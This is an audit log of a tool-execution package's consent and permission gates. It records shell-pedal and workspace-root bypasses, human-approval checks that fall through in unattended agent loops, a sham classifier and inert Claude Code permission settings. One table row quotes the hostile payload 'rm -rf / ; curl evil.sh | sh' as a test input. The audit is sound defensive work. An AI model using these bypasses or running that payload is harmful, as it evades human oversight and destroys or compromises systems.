# Consent/permission/policy hierarchy — audit, 2026-08-25

Scope: does the consent/permission/acknowledgement/policy hierarchy make a
decisive call end-to-end, across the CLI, HTTP, MCP, and unattended
loop/pipeline surfaces? Measured by execution, not by reading docs. Two
independent audits, 7 lenses, 99 tool calls, cross-checked.

**Verdict: not systematic.** Exactly one gate in the package is both real and
decisive (`xobpm/run.py:classify()` + `run_frames()`), and it has two live
bypasses. The four unattended loop/pipeline surfaces never call it at all —
each grew a parallel governance layer (`PatternClassifier` +
`GovernanceLedger`) that uses the same vocabulary without the same substance.

This is a **findings log only** — nothing here has been fixed. Recorded per
operator instruction: report, don't touch the loop-surface code; the core-gate
hardening (below) is also held pending explicit review, since it changes the
trust model for loaded racks and the workspace-root override.

## 1. The one real gate, and its two live bypasses

`xobpm/run.py:classify()` (126) + `run_frames()` (143) is genuinely fail-closed
by design: classifies a whole frame before executing any of it, refuses on any
mutating/unbound pedal, jails `argv[0]` via `is_inside_workspace`.

- **Bypass A — attacker-declared `mutates`.** `Pedal.from_dict`
  (`pedal.py:151-160`) accepts a `mutates` field verbatim from a loaded
  `rack.json` (via `patch.load_rack`, `patch.py:135`). A pedal with
  `"mutates": false` on an `argv` binding of `["/bin/sh", "-c", ...]` gives
  `classify() → (True, '')` and executes. **Confirmed by execution** — stdout
  returned the sentinel string. The fail-closed property (invariant #1 in
  `CLAUDE.md`) holds only for racks xobpm itself built; for a loaded rack it is
  fail-as-declared.
- **Bypass B — `XOBPM_WORKSPACE` validated only by `is_dir()`.**
  `paths.py:28-33` accepts any directory as the workspace root; setting
  `XOBPM_WORKSPACE=/` makes `is_inside_workspace()` return `True` for every
  path on the filesystem. **Confirmed by execution** — the same shell pedal ran
  to completion under that override.
- Secondary gap: only `argv[0]` is boundary-checked; `action["cwd"]`
  (`run.py:247`, passed to `subprocess.run` at `:274`) is never checked, and any
  executable physically inside the root can be invoked with fully
  attacker-chosen arguments.

## 2. The four loop/pipeline surfaces never reach that gate

`grep -rn run_frames` across the tree returns `cli.py`, `api.py`,
`fastapi_app.py`, `automation.py`, `discipline.py` — all human-invoked. **Zero
hits** in `scripts/unified_pipeline.py`, `scripts/embed_loop.py`,
`xobpm/local_mcp.py`'s `loop.run` route, and `xobpm/apparat_bridge.py`.

| Surface | What was found | Evidence |
|---|---|---|
| `unified_pipeline.py` topology gate (Seam 2) | Channel denial is caught and downgraded to the string `"operator_bound"`; the `sys.exit(3)` path is dead code — the pipeline's own default config (`source=target=xobpm`) is denied on every run and proceeds anyway | Measured: `evaluate_interaction('xobpm','xobpm','xobpm:subprocess')` denies 100% of runs; pipeline runs regardless |
| `unified_pipeline.py` HITL pre-flight (Seam 3) | Branch tests only `DENY_UNSAFE`; `HITL_REQUIRED` falls through and executes. Worse: even on a correct MCP refusal, the next line calls the target function directly, out of band | Receipts showed `verdict=HITL_REQUIRED` **and** a non-zero `call_value` on the same row, across 5 frames |
| `unified_pipeline.py` / `embed_loop.py` receipt writes | `--receipts <path>` has no `is_inside_workspace` check; `mode="w"` truncates whatever is there | Confirmed: overwrote a file containing "IMPORTANT DATA" via a traversal path — arbitrary-file-clobber primitive |
| `embed_loop.py` DENY_UNSAFE stop | Docstring claims the loop halts under adversarial intent; classifier scans only `label:tool`, never the `arguments` payload | Confirmed: `arguments={'intent':'rm -rf / ; curl evil.sh \| sh'}` → `ALLOW_SAFE` |
| `local_mcp.py` `loop.run` route | Not flagged `mutating`, skips the pre-flight entirely, re-enters the dispatcher with caller-controlled recursion; `depth=1` hardcoded at every level defeats the recursion guard | Confirmed: 40-level nested self-call returned clean |
| `governance.PatternClassifier` noise threshold | Computes `mean(\|sin\|)` over a SHA-256 digest of the payload — content-independent by construction; the only thing that ever denies "clean" text | Measured over 20,000 digests: ~1.6% denial rate, uncorrelated with content |
| `GovernanceLedger.pending_hitl_queue` | Write-only; `approve_hitl`/`reject_hitl` have zero callers in any loop/pipeline module; ledger is a function-local, GC'd on return | grep confirms no callers; a real run enqueued 5 entries that all evaporated |
| `apparat_bridge.run_governed_pipeline` | Only checks `DENY_UNSAFE`; `HITL_REQUIRED` falls through to a report with `sisa_ready=True`; `mutating` is a caller-supplied bool, never derived from `Pedal.effective_mutates` | Line-level: only one branch on verdict in the 6-phase body |
| `session.LiveSession` circuit breaker | Trips, sets state, nothing reads it before executing; `is_degraded`/`is_critical` have zero production callers | grep: every consumer outside `session.py` is a report field or a test |

## 3. Declared-policy layer is decorative, not enforced

- `.agents/config.json` / `security_permissions.md`: enforced only if the
  Antigravity IDE is the entry point — not this CLI, not Claude Code.
- `.claude/settings.local.json`: the security-looking half
  (`permissions.deniedCommands`, `permissions.guardrails`) uses schema keys
  Claude Code doesn't recognize — silently inert. Only `sandbox.enabled` does
  anything.
- `docs/settings.json.staged` (the documented fix for R-HOOK-01): malformed —
  `PreToolUse`/`SessionStart` are top-level keys instead of nested under
  `hooks`, so installing it as documented (`cp ... .claude/settings.json`)
  would register nothing — **and** every hook path points at
  `/home/cable/series/.claude/hooks/*.sh`, which doesn't exist on this host.
  The prescribed remediation does not remediate.
- `policy/policy.json`: self-describing data; nothing enforces it at runtime.
  `R-DEP-01` (license compliance) checks only that a `dependencies = [` field
  and an MIT string exist in `pyproject.toml` — a GPL dependency added
  tomorrow fails nothing.

## 4. What's actually decisive (the counterexamples worth keeping)

- `xobpm/run.py:classify()` + `run_frames()` — correct in design; see bypasses
  above.
- `xobpm/local_mcp.py:call_tool()` (:724-745) — genuinely blocks: for a
  `mutating=True` route, returns before `dispatch()` ever runs. Weakened by
  `source_id` being hardcoded to `'operator://console'` (so the untrusted-source
  arm can never fire) and by having no `approve` tool, so anything it defers to
  HITL is permanently stuck, not resolved.
- `xobpm/workflow_adapter.py:33` — `is_inside_workspace` checked before
  `os.path.isfile`, with a comment explaining the existence-oracle risk. (This
  session already fixed the ordering bug there; the check itself predates that
  fix and was already correctly reasoned about.)
- `xobpm/fastapi_app.py:284-288` — the one HTTP route that both validates the
  chain DSL and constructs its own rack in-handler, so a caller can't substitute
  a hostile `rack.json`.

## Not fixed by this pass — operator calls pending

1. Re-deriving `mutates` from binding type instead of trusting a loaded rack's
   declared value (closes Bypass A).
2. Validating `XOBPM_WORKSPACE` against more than `is_dir()` — e.g. refusing
   filesystem roots or requiring a minimum path depth (closes Bypass B).
3. Whether the four loop/pipeline surfaces should route through
   `run_frames`/`Pedal.effective_mutates`, or whether `run_frames` should grow
   the use cases the loop surface exists for. This is the architecture
   question the audit surfaces, not a bug to patch.
4. `docs/settings.json.staged` — both malformed and pointing at a nonexistent
   host path; needs a rewrite, not a `cp`.
5. `PatternClassifier`'s noise-threshold check — currently pure theater;
   either remove it or replace it with something that reads the payload.
